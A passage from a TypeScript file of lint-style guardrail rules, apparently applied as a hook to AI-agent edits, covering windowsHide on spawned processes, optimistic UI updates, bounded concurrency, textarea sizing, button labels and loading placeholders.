    catch { return { fixed: [], remaining: findings }; } // read-only file: report instead of fixing
    // The write has already happened, so the re-check is not allowed to discard what it recorded.
    // A hand-authored rule is user input reaching this path - a bad glob throws straight out of
    // checkFile - and letting that unwind would leave the file rewritten on disk with `fixed` lost:
    // no announcement, no ledger row, a working tree silently different from what the agent wrote.
    try { return { fixed, remaining: checkPath(file, stage) }; }
    catch { return { fixed, remaining: [] }; }
}

/** Repairs that need the whole file, keyed by rule id; `lines` limits them to the reported calls. */
const CONTENT_FIXERS: Record<string, (content: string, lines: Set<number>) => string> = {
    "proc-windows-hide": (content, lines) => addWindowsHide(content, lines),
};

/** The child_process functions that start a process (and so can create a console window). */
const SPAWNERS = new Set(["spawn", "spawnSync", "exec", "execSync", "execFile", "execFileSync"]);

/**
 * Local names a file binds to a process-spawning child_process function, covering both
 * `import { spawn } from "node:child_process"` and `const { spawn } = require("child_process")`,
 * and renames (`spawnSync as run` is tracked as `run`). Everything else the module exports is
 * ignored, which is what keeps `regex.exec` and `db.exec` out of the scan.
 */
function spawnerBindings(content: string): string[] {
    const names = new Set<string>();
    const stmt = /(?:import|(?:const|let|var))\s*\{([^}]*)\}\s*(?:from\s*|=\s*require\(\s*)["'](?:node:)?child_process["']/g;
    for (const m of content.matchAll(stmt)) {
        for (const part of m[1]!.split(",")) {
            const [orig, alias] = part.trim().split(/\s+as\s+/).map((s) => s.trim());
            if (orig && SPAWNERS.has(orig)) names.add(alias || orig);
        }
    }
    return [...names];
}

/**
 * Process-spawning calls whose inline options object omits `windowsHide`. On Windows a child
 * console application spawned from a process without a console of its own (a daemon, a hook, a
 * detached background task) pops a visible console window; `windowsHide: true` suppresses it.
 *
 * Precision (the reason this is code and not a regex): the call is read by BALANCING PARENS, so
 * an options object spread over several lines is judged as a whole rather than line by line, and
 * three shapes are deliberately not flagged because the file does not prove a defect -
 *   - `stdio: "inherit"`: the child runs in the user's own terminal on purpose. NOT proof of
 *     safety, and the npm launcher (bin/enigma.mjs) is the case that showed it: it inherits
 *     whatever its parent had, which from a hook or an MCP client is three pipes and no
 *     console, so Windows allocated a fresh one per turn. A spawn site reachable both from a
 *     terminal and from a hook has to decide at run time - `windowsHide` keyed on whether any
 *     stdio is a TTY - and this rule cannot see which kind of caller a file has;
 *   - options passed as a variable (`spawn(bin, args, opts)`, no inline object): unknowable here;
 *   - an object that spreads another (`{ ...spawnOpts, env }`): the spread may carry the flag.
 * An `enigma:` note inside the call is the explicit escape hatch (e.g. a deliberately visible
 * terminal). Only calls to bindings actually imported from child_process are considered, which
 * is what keeps `regex.exec(...)` and `db.exec(...)` out of the results.
 */
export function missingWindowsHide(content: string): { line: number; detail: string; }[] {
    return unhiddenSpawns(content).map((s) => ({ line: content.slice(0, s.start).split("\n").length, detail: s.name }));
}

/** One call to a child_process spawner that can pop a window, and where its options go. */
interface UnhiddenSpawn {
    start: number;
    name: string;
    /** Index just past the `{` of an inline options object, or -1 when the call passes none. */
    objectOpen: number;
    /** Where `, { windowsHide: true }` goes when there is no options object. */
    insertAt: number;
}

/**
 * The top-level arguments of the call whose `(` is at `open`: their spans and the closing paren.
 * Strings, template literals and comments are skipped so a `)` or `,` inside them is not read as
 * syntax. Returns null for a call that never closes (a truncated or broken file).
 */
function spawnArguments(content: string, open: number): { args: { from: number; to: number; }[]; close: number; } | null {
    const args: { from: number; to: number; }[] = [];
    let depth = 0;
    let from = open + 1;
    // Bounded like callArguments, so an unbalanced paren in a minified line cannot stall the hook.
    const limit = Math.min(content.length, open + 8000);
    for (let i = open + 1; i < limit; i++) {
        const ch = content[i]!;
        if (ch === "\"" || ch === "'" || ch === "`") {
            for (i++; i < content.length && content[i] !== ch; i++) if (content[i] === "\\") i++;
        } else if (ch === "/" && content[i + 1] === "/") {
            const eol = content.indexOf("\n", i);
            i = eol === -1 ? content.length : eol;
        } else if (ch === "/" && content[i + 1] === "*") {
            const end = content.indexOf("*/", i + 2);
            i = end === -1 ? content.length : end + 1;
        } else if (ch === "(" || ch === "[" || ch === "{") depth++;
        else if ((ch === ")" || ch === "]" || ch === "}") && depth > 0) depth--;
        else if (ch === "," && depth === 0) { args.push({ from, to: i }); from = i + 1; }
        else if (ch === ")" && depth === 0) {
            if (content.slice(from, i).trim()) args.push({ from, to: i });
            return { args, close: i };
        }
    }
    return null;
}

/**
 * Every spawner call in `content` that would start a console child without `windowsHide`, with
 * enough position to repair it. Two shapes are defects: an inline options object without the
 * flag, and a call that passes NO options at all (`spawnSync("git", args)`, `exec(cmd, cb)`) -
 * the second used to slip through because "no `{`" was read as "options from a variable". What
 * stays unflagged is what the file cannot prove: options in a variable, a spread, `stdio:
 * "inherit"`, or an `enigma:` note on the call.
 */
function unhiddenSpawns(content: string): UnhiddenSpawn[] {
    const bindings = spawnerBindings(content);
    if (bindings.length === 0) return [];
    const original = spawnerOriginals(content);
    const out: UnhiddenSpawn[] = [];
    const call = new RegExp(`(?<![.\\w$])(${bindings.join("|")})\\s*\\(`, "g");
    const quoted = inLiteral(content);
    for (const m of content.matchAll(call)) {
        if (quoted(m.index)) continue; // fixture text or a comment, not a call
        const open = m.index + m[0].length - 1;
        const parsed = spawnArguments(content, open);
        if (!parsed) continue;
        const eol = content.indexOf("\n", parsed.close);
        const text = content.slice(m.index, eol === -1 ? content.length : eol);
        if (/windowsHide|enigma:|"inherit"|'inherit'/.test(text)) continue;
        const args = parsed.args.map((a) => ({ ...a, src: content.slice(a.from, a.to).trim() }));
        const callback = (src: string): boolean => /^(?:async\s+)?(?:function\b|\([^)]*\)\s*=>|[A-Za-z_$][\w$]*\s*=>)/.test(src);
        // exec(command, options, cb) takes options second; every other spawner takes them third.
        const slot = /^exec(?:Sync)?$/.test(original.get(m[1]!) ?? m[1]!) ? 1 : 2;
        const literal = args.findIndex((a, i) => i >= 1 && a.src.startsWith("{"));
        if (literal !== -1) {
            if (/\.\.\.[A-Za-z_$]/.test(args[literal]!.src)) continue; // a spread may already carry it
            out.push({ start: m.index, name: m[1]!, objectOpen: content.indexOf("{", args[literal]!.from) + 1, insertAt: -1 });
            continue;
        }
        const positional = args.filter((a) => !callback(a.src));
        if (positional.length === 0 || positional.length > slot) continue; // options in a variable: unknowable here
        // No options at all: they go before a trailing callback, or after the last argument.
        const firstCallback = args.find((a) => callback(a.src));
        out.push({ start: m.index, name: m[1]!, objectOpen: -1, insertAt: firstCallback ? firstCallback.from : args[args.length - 1]!.to });
    }
    return out;
}

/**
 * A predicate telling whether an offset sits inside a string, template literal or comment. One
 * linear pass; a template's `${...}` is treated as part of the literal, which is the safe side
 * here (a call written inside one is missed, never invented).
 */
function inLiteral(content: string): (index: number) => boolean {
    const spans: [number, number][] = [];
    for (let i = 0; i < content.length; i++) {
        const ch = content[i]!;
        let end = -1;
        if (ch === "\"" || ch === "'" || ch === "`") {
            let j = i + 1;
            for (; j < content.length && content[j] !== ch; j++) {
                if (content[j] === "\\") j++;
                else if (ch !== "`" && content[j] === "\n") break; // an unterminated quote ends at the line
            }
            end = j;
        } else if (ch === "/" && content[i + 1] === "/") {
            const eol = content.indexOf("\n", i);
            end = eol === -1 ? content.length : eol;
        } else if (ch === "/" && content[i + 1] === "*") {
            const close = content.indexOf("*/", i + 2);
            end = close === -1 ? content.length : close + 1;
        }
        if (end !== -1) { spans.push([i, end]); i = end; }
    }
    return (index) => {
        let lo = 0, hi = spans.length - 1;
        while (lo <= hi) {
            const mid = (lo + hi) >> 1;
            const [from, to] = spans[mid]!;
            if (index < from) hi = mid - 1;
            else if (index > to) lo = mid + 1;
            else return true;
        }
        return false;
    };
}

/** Local binding -> the child_process export it names (`spawnSync as run` maps run -> spawnSync). */
function spawnerOriginals(content: string): Map<string, string> {
    const map = new Map<string, string>();
    const stmt = /(?:import|(?:const|let|var))\s*\{([^}]*)\}\s*(?:from\s*|=\s*require\(\s*)["'](?:node:)?child_process["']/g;
    for (const m of content.matchAll(stmt)) {
        for (const part of m[1]!.split(",")) {
            const [orig, alias] = part.trim().split(/\s+as\s+/).map((s) => s.trim());
            if (orig && SPAWNERS.has(orig)) map.set(alias || orig, orig);
        }
    }
    return map;
}

/**
 * Add `windowsHide: true` to every call `unhiddenSpawns` reports, editing from the end so earlier
 * positions stay valid. Deterministic, so the hook repairs the file before anything can run it
 * instead of trusting the agent to act on the message.
 */
export function addWindowsHide(content: string, lines?: Set<number>): string {
    let out = content;
    for (const s of unhiddenSpawns(content).reverse()) {
        // Only the calls the caller asked about: the hook passes the lines the edit touched, so code
        // the agent never wrote is never rewritten.
        if (lines && !lines.has(lineOfOffset(content, s.start))) continue;
        if (s.objectOpen !== -1) {
            // Insert as the first property, in the object's own layout: after the whitespace that
            // follows `{`, so `{ cwd }` becomes `{ windowsHide: true, cwd }` and a multi-line
            // object gets its own indented line.
            const gap = /^\s*/.exec(out.slice(s.objectOpen))![0];
            const at = s.objectOpen + gap.length;
            const prop = out[at] === "}" ? (gap.includes("\n") ? "windowsHide: true," : " windowsHide: true ") : (gap.includes("\n") ? `windowsHide: true,${gap}` : `${gap ? "" : " "}windowsHide: true, `);
            out = `${out.slice(0, at)}${prop}${out.slice(at)}`;
        } else {
            const rest = out.slice(s.insertAt);
            // Before a callback the insertion point is that argument's start, after its leading space.
            const lead = /^\s*/.exec(rest)![0];
            out = s.insertAt === 0 || !/[,(]\s*$/.test(out.slice(0, s.insertAt))
                ? `${out.slice(0, s.insertAt)}, { windowsHide: true }${rest}`
                : `${out.slice(0, s.insertAt)}${lead}{ windowsHide: true },${lead || " "}${rest.slice(lead.length)}`;
        }
    }
    return out;
}

// --- optimistic UI: a reversible mutation that waits for the server -------------------

/** An awaited call that CHANGES server state, in the shapes a UI file actually writes. */
const MUTATING_REQUEST = /method:\s*["'`](POST|PUT|PATCH|DELETE)|\b(?:axios|api|\$fetch|http|client)\.(?:post|put|patch|delete)\s*\(/i;

/**
 * A write of the ENTITY the mutation is about: drop it from the list, patch it in place, or flip
 * its flag. Chrome flags (`setSaving(false)`, `setOpen(false)`) are deliberately NOT this shape -
 * every handler has them, including the ones that legitimately wait for the server, so counting
 * them was what produced every false positive in the first measurement.
 */
const ENTITY_WRITE = /\bset[A-Z]\w*\s*\(\s*(?:\(?\w+\)?\s*=>\s*)?[\w.]*\.(?:filter|map|slice|concat)\s*\(|\bset[A-Z]\w*\s*\(\s*!/;

/**
 * Evidence the file already applies an optimistic update and can undo it.
 *
 * The undo half is matched as CODE, not as a word: bare `rollback|revert` also matched
 * `rollbackMigration`, `revertChanges`, a `revert` class name or a comment, and any one of those
 * silently turned the rule off for every mutation in the file. Requiring a call or a known option
 * name keeps the mitigation meaningful while still clearing a real implementation.
 */
const OPTIMISTIC_SIGNAL = /useOptimistic|onMutate|optimisticData|setQueryData|rollbackOnError|\brollback\s*[(:]|\brevert\s*[(:]|previous[A-Z_]/;

/**
 * The escape hatch, and it is scoped to the HANDLER rather than the file. The rule's message tells
 * the model to mark the line, so honouring the marker file-wide would silence every other mutation
 * in the same component - a wider exemption than the one that was asked for, granted silently.
 */
const ALLOW_SERVER_FIRST = /enigma:allow-server-first/;

/** The binding an awaited call's result was assigned to (`const updated = await ...`), if any. */
const RESULT_BINDING = /(?:const|let|var)\s+(\w+)\s*=\s*(?:await\s+)?/;

/** How far the block scan looks in each direction, so a pathological file cannot stall the hook. */
const BLOCK_LOOKBACK = 120;
const BLOCK_LOOKAHEAD = 200;

/**
 * The innermost brace block containing `index`, found by balancing outwards from that line.
 *
 * Both scans stop on an EXPLICIT flag, never on `start !== index`. A one-line handler opens (or
 * closes) its block on the flagged line itself, where the positional test never trips: the scan
 * then ran on and snapped to an outer block, and the forward window could stretch the whole
 * BLOCK_LOOKAHEAD past the handler - attributing an unrelated state write to this call, which for
 * a blocking rule is a false positive with a real cost.
 */
function enclosingBlock(lines: string[], index: number): { start: number; end: number; } {
    let depth = 0;
    let start = index;
    let foundStart = false;
    for (let i = index; i >= 0 && index - i < BLOCK_LOOKBACK && !foundStart; i--) {
        const line = lines[i]!;
        for (let c = line.length - 1; c >= 0; c--) {
            if (line[c] === "}") depth++;
            else if (line[c] === "{") {
                if (depth === 0) { start = i; foundStart = true; break; }
                depth--;
            }
        }
    }
    depth = 0;
    let end = index;
    let foundEnd = false;
    for (let i = start; i < lines.length && i - start < BLOCK_LOOKAHEAD && !foundEnd; i++) {
        for (const ch of lines[i]!) {
            if (ch === "{") depth++;
            else if (ch === "}") {
                depth--;
                if (depth === 0) { end = i; foundEnd = true; break; }
            }
        }
    }
    return { start, end: Math.max(end, index) };
}

/**
 * Handlers that change server state and only then touch the UI - the row is dropped, or the flag
 * flipped, AFTER the round trip - with nothing optimistic anywhere in the file.
 *
 * Three conditions make it precise, and each one removed a measured class of false positive:
 * the state write must be an ENTITY write and not a chrome flag; it must not consume the awaited
 * call's own result (a value only the server can produce cannot be applied before the call, so
 * `setPref(updated)` is correct code); and no entity write may precede the call, which is what an
 * already-optimistic handler looks like. Measured over 2762 UI files / 386 mutating request sites
 * of real product repositories: 5 findings, every one the same genuine shape (delete a row, wait,
 * then filter it out of the list), 0 false positives.
 *
 * The `absent`-style exclusion is applied HERE rather than on the rule because checkFile only
 * honours `absent` for pattern rules - a fileCheck owns its own mitigation test.
 */
export function serverFirstMutation(content: string): { line: number; detail: string; }[] {
    if (OPTIMISTIC_SIGNAL.test(content)) return [];
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || !MUTATING_REQUEST.test(line)) continue;
        const { start, end } = enclosingBlock(lines, i);
        if (lines.slice(start, end + 1).some((l) => ALLOW_SERVER_FIRST.test(l))) continue;
        if (lines.slice(start, i).some((l) => ENTITY_WRITE.test(l))) continue;
        // The result binding may sit a few lines above the flagged line, since the options object
        // a request is written with routinely puts `method:` below the call it belongs to.
        let binding = "";
        for (let b = i; b >= Math.max(0, i - 4) && !binding; b--) binding = RESULT_BINDING.exec(lines[b]!)?.[1] ?? "";
        const uses = binding ? new RegExp(`\\b${binding}\\b`) : null;
        const write = lines.slice(i + 1, end + 1).find((l) => {
            if (COMMENT_LINE.test(l)) return false;
            const at = ENTITY_WRITE.exec(l);
            if (!at) return false;
            // The response only excuses the wait when its value FLOWS INTO the update, so the test
            // is on the setter's argument alone. `if (res.ok) setItems(...)` uses the response as a
            // GUARD - the update still waits for the round trip, which is the defect itself - and
            // testing the whole line read that as legitimate and let it through.
            return !uses?.test(l.slice(at.index));
        });
        if (write) out.push({ line: i + 1, detail: `the UI is only updated after the request resolves: ${write.trim().slice(0, 80)}` });
    }
    return out;
}

/**
 * Asking the data layer to go and fetch the truth again: the router, the cache, the query.
 * `mutate` is narrowed to the no-argument and cache-key forms on purpose - the bare
 * `mutate(values)` of a react-query mutation is how you SEND one, not how you reload.
 */
const REVALIDATE_AFTER = /\brouter\.refresh\s*\(|\brevalidatePath\s*\(|\brevalidateTag\s*\(|\binvalidateQueries\s*\(|\binvalidateAll\s*\(|\brefetch\s*\(|\bmutate\s*\(\s*[)"'`]/;

/**
 * Handlers that send a mutation and then ask the server for the answer - `await save(values)`
 * followed by a refetch, a router refresh or a cache invalidation. The UI does update; it
 * updates a round trip late, which is the same wait serverFirstMutation blocks, wearing a
 * different name.
 *
 * This is that rule's complement. It exists because that one can only see a defect it has
 * evidence FOR - a local state write placed after the call - and the commonest shape an agent
 * writes has no local write at all. What it must NOT do is report the absence itself: measured
 * over 1038 component files, "a mutation and no local write" matches 445 sites, including
 * `fetch("/api/shutdown", { method: "POST" })`, where waiting for the server is the only
 * correct behaviour. An absence is not evidence. The revalidation IS: it says out loud that
 * this handler expects the screen to change, and that it is willing to wait for the network to
 * find out how.
 *
 * The two rules partition their sites rather than overlap: an entity write anywhere in the
 * handler hands it to serverFirstMutation, which either finds it already optimistic (a write
 * before the call) or reports the shape it owns.
 *
 * Warn, not block: a revalidation after a mutation is right when the server computes something
 * the client cannot predict, and the file does not say whether it does. So this one says its
 * piece and gets out of the way, while serverFirstMutation keeps blocking.
 * `enigma:allow-server-first` in the handler silences both.
 */
export function mutationWithoutOptimisticUpdate(content: string): { line: number; detail: string; }[] {
    if (OPTIMISTIC_SIGNAL.test(content)) return [];
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || !MUTATING_REQUEST.test(line)) continue;
        const { start, end } = enclosingBlock(lines, i);
        const body = lines.slice(start, end + 1);
        if (body.some((l) => ALLOW_SERVER_FIRST.test(l))) continue;
        if (body.some((l) => !COMMENT_LINE.test(l) && ENTITY_WRITE.test(l))) continue;
        // AFTER the call, not anywhere in the handler: a refetch set up above it is somebody
        // else's subscription, while one below it is this handler waiting on the round trip.
        const reload = lines.slice(i + 1, end + 1).find((l) => !COMMENT_LINE.test(l) && REVALIDATE_AFTER.test(l));
        if (reload) out.push({ line: i + 1, detail: `the screen only changes once the server answers: ${reload.trim().slice(0, 80)}` });
    }
    return out;
}

// --- unbounded parallel fan-out --------------------------------------------------------

/** Waiting on a whole array of promises at once. */
const PROMISE_FANOUT = /\bPromise\.(all|allSettled)\s*\(/;

/** Waited on a literal list of calls: the count is written down, so it is bounded by construction. */
const FANOUT_LITERAL = /\bPromise\.(all|allSettled)\s*\(\s*\[/;

/** The list comes from somewhere else - a directory, a query, a response - so nothing caps it. */
const FANOUT_MAPPED = /\.\s*map\s*\(/;

/**
 * Mapping over an object's own keys or values. The object is a shape written in the source, so
 * its size is as fixed as a literal array's - `Object.values(runtimeDirs).map(mkdir)` creates
 * exactly as many directories as the code declares. Measured: this was the rule's only false
 * positive across 6296 files.
 */
const FANOUT_OVER_OBJECT = /\bObject\.(values|keys|entries)\s*\(/;

/**
 * Work heavy enough that doing it once per element is what hurts: a process, a socket, a file
 * handle, a database round trip. Cheap per-item work (string building, arithmetic) fans out to
 * thousands harmlessly and must not be flagged.
 */
const EXPENSIVE_PER_ITEM = /\b(?:fetch|spawn|spawnSync|exec|execSync|execFile|execFileSync|request)\s*\(|\b(?:readFile|writeFile|readFileSync|writeFileSync|copyFile|rm|mkdir)\s*\(|\.\s*(?:query|findMany|aggregate|createMany|send|upload|download)\s*\(/;

/**
 * Something in the file already bounds concurrency, so the author has thought about it. Named
 * limiters, an explicit concurrency option, and the chunk/batch idiom all count.
 */
const CONCURRENCY_BOUND = /\bp-?[Ll]imit\b|\bpMap\b|\bBottleneck\b|\bSemaphore\b|\bconcurrency\b|\bchunk(?:ed|s)?\s*\(|\bbatch(?:ed|es)?\s*\(/;

/** Lines after `Promise.all(` that still belong to the call, for the shapes people actually write. */
const FANOUT_WINDOW = 6;

/**
 * `Promise.all` over a list nobody counted, doing something expensive per element.
 *
 * This is how an agent takes a machine down without writing anything that looks dangerous:
 * `await Promise.all(files.map(f => readFile(f)))` is idiomatic, reviews cleanly, and opens one
 * handle per element - which is fine for the ten files in the author's head and fatal for the
 * fifty thousand the glob actually returns. The same line with `spawn` is a fork bomb with good
 * manners. Nothing about the shape says how long the list is, which is precisely the defect.
 *
 * Three narrowings keep it off the ninety-nine percent of fan-outs that are fine. A literal
 * array is bounded by construction - `Promise.all([a(), b()])` is two calls, written down. The
 * per-item work must be expensive; mapping arithmetic over ten thousand items costs nothing.
 * And any concurrency bound in the file - a limiter, a `concurrency` option, the chunk/batch
 * idiom - means the author already answered the question, so the rule stays quiet.
 *
 * Warn, not block: the right cap depends on what the list is and what the work costs, and the
 * file cannot say. The point is to make the count a decision rather than an accident.
 */
export function unboundedFanout(content: string): { line: number; detail: string; }[] {
    if (CONCURRENCY_BOUND.test(content)) return [];
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || !PROMISE_FANOUT.test(line) || FANOUT_LITERAL.test(line)) continue;
        const window = lines.slice(i, Math.min(lines.length, i + FANOUT_WINDOW)).filter((l) => !COMMENT_LINE.test(l));
        const text = window.join("\n");
        if (!FANOUT_MAPPED.test(text) || FANOUT_OVER_OBJECT.test(text)) continue;
        const heavy = EXPENSIVE_PER_ITEM.exec(text);
        if (heavy) out.push({ line: i + 1, detail: `one ${heavy[0].replace(/[\s(.]/g, "")} per element, and nothing says how many elements there are` });
    }
    return out;
}

// --- textarea: the one input the user can resize ---------------------------------------

/** A real DOM textarea. Case-SENSITIVE: a capitalised <Textarea> is a component whose own file owns the bounds. */
const TEXTAREA = /<textarea\b/;

/** A lower bound on the height: the rows attribute, an explicit minimum, or a fixed height. */
const TEXTAREA_LOWER = /\brows\s*=|\brows:\s*\d|min-h-|min-height|minHeight|\bh-\[|\bh-\d|height\s*:\s*\d/;

/** An upper bound, in the dialects a project writes it in. */
const TEXTAREA_UPPER = /max-h-|max-height|maxHeight/;

/** The element cannot be dragged, so its rows or height already fix its size. */
const TEXTAREA_FIXED = /resize-none|resize\s*:\s*none/;

/** It grows with its CONTENT, so an upper bound is needed even when it cannot be dragged. */
const TEXTAREA_AUTOSIZE = /field-?sizing|scrollHeight|autosize|auto-size|TextareaAutosize|textarea-autosize/i;

/**
 * Textareas with no floor or no ceiling on their size.
 *
 * Both bounds are read from the WHOLE file, deliberately: the fix that scales is one rule on the
 * shared component or one base stylesheet rule, and a check that kept firing after that fix would
 * train the model to ignore it. `resize-none` clears only the CEILING, and only when nothing in the
 * file autosizes - an element that cannot be dragged and does not grow is already bounded by its
 * rows, while one that grows with its content is not.
 *
 * MEASURED over a 2762-file UI corpus, 38 files of which hold a lowercase <textarea>: 17 sites in
 * 12 files carry no upper bound, every one a genuine resizable textarea, and 0 carry no lower bound
 * - so the ceiling half has a real backlog, which is what puts the rule at the diff stage, while the
 * floor half is a scaffolding guard that only fires on a bare <textarea> written from now on.
 */
export function textareaSizeBounds(content: string): { line: number; detail: string; }[] {
    const lower = TEXTAREA_LOWER.test(content);
    const upper = TEXTAREA_UPPER.test(content);
    const fixed = TEXTAREA_FIXED.test(content) && !TEXTAREA_AUTOSIZE.test(content);
    if (lower && (upper || fixed)) return [];
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line) || !TEXTAREA.test(line)) continue;
        const missing: string[] = [];
        if (!lower) missing.push("no minimum size: no rows, min-height or fixed height");
        if (!upper && !fixed) missing.push("no maximum size: no max-height, and it can be dragged or grows with its content");
        if (missing.length) out.push({ line: i + 1, detail: missing.join("; ") });
    }
    return out;
}

// --- elements read across lines ---------------------------------------------------------

/**
 * Every `<tag ...>children</tag>` in a file, with the opening tag read the way JSX parses it:
 * a `{...}` expression or a quoted value is skipped whole, so `onClick={() => remove(id)}` does
 * not end the tag at its `=>`, and an element whose attributes span lines is still one element.
 * Self-closing elements come back with empty children. `tag` is the element name pattern.
 */
function elementsOf(content: string, tag: string): { line: number; attrs: string; children: string; }[] {
    const out: { line: number; attrs: string; children: string; }[] = [];
    const open = new RegExp(`<(${tag})\\b`, "g");
    for (let m = open.exec(content); m; m = open.exec(content)) {
        let i = m.index + m[0].length;
        let depth = 0;
        let quote = "";
        for (; i < content.length; i++) {
            const c = content[i]!;
            if (quote) { if (c === quote) quote = ""; continue; }
            if (c === "\"" || c === "'" || c === "`") { if (depth === 0 || c === "`") quote = c; continue; }
            if (c === "{") depth++;
            else if (c === "}") depth = Math.max(0, depth - 1);
            else if (c === ">" && depth === 0) break;
        }
        if (i >= content.length) break;
        const attrs = content.slice(m.index + m[0].length, i);
        const line = content.slice(0, m.index).split("\n").length;
        if (attrs.endsWith("/")) { out.push({ line, attrs, children: "" }); continue; }
        const close = content.indexOf(`</${m[1]}`, i + 1);
        if (close < 0) continue;
        out.push({ line, attrs, children: content.slice(i + 1, close) });
        open.lastIndex = i + 1;
    }
    return out;
}

/**
 * Actions with a universally understood glyph. The repeated row/card ones are icon-only; the
 * creating ones (add/new/create) are primary buttons whose fix is icon PLUS label, not a bare word.
 */
const TEXT_ACTION = /^(?:copy|remove|delete|edit|rename|duplicate|clone|download|share|refresh|reload|archive|trash|add|new|create)(?:\s+[a-z][\w-]*){0,2}$/i;

/**
 * Buttons whose whole content is a written action and nothing else: no icon, no element, no
 * expression. Read across lines and through arrow-function attributes, which is the shape agents
 * actually write (`<Button variant="ghost" onClick={() => remove(t.id)}>Remove</Button>`) and the
 * one the earlier single-line regex never matched. A button that already carries any element
 * (an svg, an Icon component) is icon-plus-label and passes; a `{...}` child is dynamic text the
 * file cannot read and passes too.
 */
export function textActionButtons(content: string): { line: number; detail: string; }[] {
    if (content.includes("enigma:allow-text-actions")) return [];
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    for (const el of elementsOf(content, "button|Button")) {
        if (/[<{]/.test(el.children)) continue;
        const text = el.children.replace(/\s+/g, " ").trim();
        if (!TEXT_ACTION.test(text)) continue;
        if (/enigma:/.test(lines[el.line - 1] ?? "")) continue;
        out.push({ line: el.line, detail: `"${text}" is the button's only content` });
    }
    return out;
}

/**
 * A whole-component early return that swaps the entire render for a placeholder:
 * `if (!data) return <XSkeleton />`, `if (loading) return <Loading />`. The returned element must
 * be named for a placeholder - that is what separates a loading branch from an empty state or a
 * permission gate, neither of which this rule is about.
 */
const VIEW_GUARD = /\bif\s*\(\s*(!?\s*[\w.]{1,30}(?:\s*(?:===|!==|==|!=)\s*[\w."']{1,20})?)\s*\)\s*return\s+<\s*\w*(Skeleton|Placeholder|Shimmer|Loading|Loader|Spinner)\b/;

/** The names a value carries when it holds the response that has not arrived yet. */
const LOADING_NAME = "loading|pending|fetching|data|resource|result|state|profile|items|rows|list|summary|overview|response";

/** The subset that names the WAIT itself, so it carries meaning as the right-hand side of a comparison. */
const LOADING_VALUE = "loading|pending|fetching";

/**
 * The guarded value, as the conditions that actually mean "the data is not here yet" are written.
 * A guard on anything else (a permission flag, a feature toggle, a selected id) is a different
 * branch and is deliberately not matched.
 *
 * Three forms, and no more: the bare flag (`isLoading`, `!data`), the react-query / SWR status
 * comparison (`status === "loading"`, `query.status === "pending"`), and a dotted read whose LAST
 * segment is one of the names above (`!query.data`). The comparison is accepted only when the
 * compared VALUE is a loading word, which is what keeps `role === "admin"` out. The input is the
 * condition with its whitespace already stripped.
 */
const VIEW_GUARD_LOADING = new RegExp(`^(?:!?(?:\\w{1,30}\\.)*(?:is)?(?:${LOADING_NAME})|(?:\\w{1,30}\\.)*\\w{1,30}(?:===|!==|==|!=)["']?(?:${LOADING_VALUE})["']?)$`, "i");

/** Chrome that is drawn from the component itself and never needed the response. */
const VIEW_CHROME_HEADING = /<\s*(h1|h2|h3|CardTitle|DialogTitle|PageHeader|SheetTitle|SectionTitle)\b/;

/** A literal text node - copy the component ships regardless of what the request returns. */
const VIEW_CHROME_TEXT = />\s*[A-Z][A-Za-z0-9 ,.'&:%/()-]{2,60}\s*</;

/** How far the body scan runs before giving up, so a pathological file cannot stall the hook. */
const VIEW_BODY_LOOKAHEAD = 400;

/** The marker, scoped to the guard's own block rather than to the file (the fe-server-first precedent). */
const ALLOW_VIEW_SKELETON = /enigma:allow-view-skeleton/;

/**
 * Whether an escape-hatch marker covers the flagged line. Scoped, never file-wide: a file-wide test
 * lets one marked guard silently exempt every other one in the same file, the lesson
 * fe-server-first-mutation already paid for. The window is the enclosing block extended one line up,
 * because "mark the line" is written either on the line itself or on the comment above it, and a
 * guard at top level has no block to carry the marker.
 */
function markedNearby(lines: string[], index: number, marker: RegExp): boolean {
    const { start, end } = enclosingBlock(lines, index);
    return lines.slice(Math.max(0, Math.min(start, index - 1)), end + 1).some((line) => marker.test(line));
}

/** fe-skeleton-loading's own pair, compiled once, to recognise the line that rule already owns. */
const SKELETON_GUARD = new RegExp(SKELETON_GUARD_SRC);
const SKELETON_SIGNAL = new RegExp(SKELETON_SIGNAL_SRC, "i");

/**
 * Views that replace themselves with placeholders while their data loads.
 *
 * The defect is the SCOPE of the guard, not the placeholder: a component that early-returns is
 * blanking everything it renders, including the parts that never depended on the request. So the
 * check reads the body BELOW the guard and reports it only when that body draws chrome of its own -
 * a heading or title element, or two literal text nodes. A loader component whose entire output is
 * built from the awaited value (`return <Inner {...data} />`, two children fed from `data`) has
 * neither, and is correctly left alone: there the region and the component are the same thing.
 *
 * A line fe-skeleton-loading would report is skipped here: that rule owns the `null` / bare-loader
 * return in a file with no placeholder signal at all, and reporting it twice would put two BLOCK
 * findings with two different messages on one line for one fix. When the file DOES carry a
 * placeholder signal the older rule is cleared by its own `absent`, so this one reports it and the
 * shape is covered exactly once either way.
 *
 * PRE-WIDENING MEASUREMENT over 7195 UI files of real product repositories, taken before the
 * condition set was widened to the status comparison and the dotted read: 25 placeholder guards, 13
 * findings, every one a genuine view (a settings page blanked for two strings, a dashboard blanked
 * for its tiles, three route components blanked below their own <h1>), 0 false positives. Skipping
 * comment lines is load-bearing - three of the corpus hits are commented-out guards. RE-MEASURED
 * after the widening and the fe-skeleton-loading suppression, over 7199 files: 10 findings, still 0
 * false positives (see docs/notes/guardrails.md for the full breakdown).
 */
export function viewBlankedWhileLoading(content: string): { line: number; detail: string; }[] {
    const lines = content.split("\n");
    const owned = !SKELETON_SIGNAL.test(content);
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        const match = VIEW_GUARD.exec(line);
        if (!match || !VIEW_GUARD_LOADING.test(match[1]!.replace(/\s+/g, ""))) continue;
        if (owned && SKELETON_GUARD.test(line)) continue;
        if (markedNearby(lines, i, ALLOW_VIEW_SKELETON)) continue;
        let headings = 0;
        let texts = 0;
